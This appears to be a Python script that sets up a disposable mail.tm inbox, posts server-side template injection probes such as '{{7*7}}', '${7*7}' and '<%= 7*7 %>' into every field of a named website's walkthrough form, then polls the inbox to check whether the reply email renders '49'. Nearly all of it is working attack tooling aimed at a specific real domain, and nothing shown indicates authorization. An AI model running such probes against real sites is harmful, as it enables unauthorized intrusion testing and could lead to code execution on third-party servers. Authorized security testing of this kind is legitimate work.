import urllib.request, urllib.error, json, time, ssl, random, string
ctx = ssl.create_default_context()
def jreq(url, data=None, method=None, token=None, timeout=20):
    h={"Content-Type":"application/json","Accept":"application/json"}
    if token: h["Authorization"]="Bearer "+token
    body=json.dumps(data).encode() if data is not None else None
    r=urllib.request.Request(url,data=body,method=method or ("POST" if data is not None else "GET"),headers=h)
    try:
        with urllib.request.urlopen(r,timeout=timeout,context=ctx) as resp:
            raw=resp.read()
            try: return resp.status,json.loads(raw)
            except: return resp.status,raw[:300]
    except urllib.error.HTTPError as e:
        raw=e.read()
        try: return e.code,json.loads(raw)
        except: return e.code,raw[:300]
    except Exception as e:
        return "ERR",str(e)
def rand(n=8): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))
st,dom=jreq("https://api.mail.tm/domains")
items=dom.get('hydra:member',[]) if isinstance(dom,dict) else (dom if isinstance(dom,list) else [])
domain=items[0].get('domain') if isinstance(items[0],dict) else str(items[0])
addr=f"qa{rand()}@{domain}"; pw="Str0ngPass!"+rand(4)
print("inbox:",addr); print("create:",jreq("https://api.mail.tm/accounts",{"address":addr,"password":pw})[0])
st,tok=jreq("https://api.mail.tm/token",{"address":addr,"password":pw}); token=tok.get("token")
payload={
  "name":"{{7*7}}",
  "email":addr,
  "company":"${7*7}",
  "industry":"<%= 7*7 %>",
  "priority":"#{7*7}",
  "message":"jinja2 {{7*7}} twig {{7*7}} freemarker ${7*7} erb <%= 7*7 %>",
}
print("walkthrough:",jreq("https://ami.kodegiri.com/api/walkthrough",payload)[0])
found=None
for i in range(12):
    time.sleep(10)
    st,msgs=jreq("https://api.mail.tm/messages",token=token)
    members=msgs if isinstance(msgs,list) else (msgs.get('hydra:member',[]) if isinstance(msgs,dict) else [])
    print(f"t+{(i+1)*10}s messages={len(members)}")
    if members: found=members[0]; break
if found:
    st,full=jreq(f"https://api.mail.tm/messages/{found['id']}",token=token)
    txt=full.get("text") or ""
    html=(full.get("html")[0] if isinstance(full.get("html"),list) else (full.get("html") or ""))
    print("SUBJECT:",full.get("subject"))
    print("--- TEXT ---"); print(txt[:800])
    print("--- HTML snippet contains 49? ---")
    print("HAS_49_SUBJECT:", "49" in (full.get("subject") or ""))
    print("HAS_49_TEXT:", "49" in txt)
    print("HAS_49_HTML:", "49" in html)
    print("LITERAL_7x7_HTML:", "7*7" in html)
else:
    print("no email")
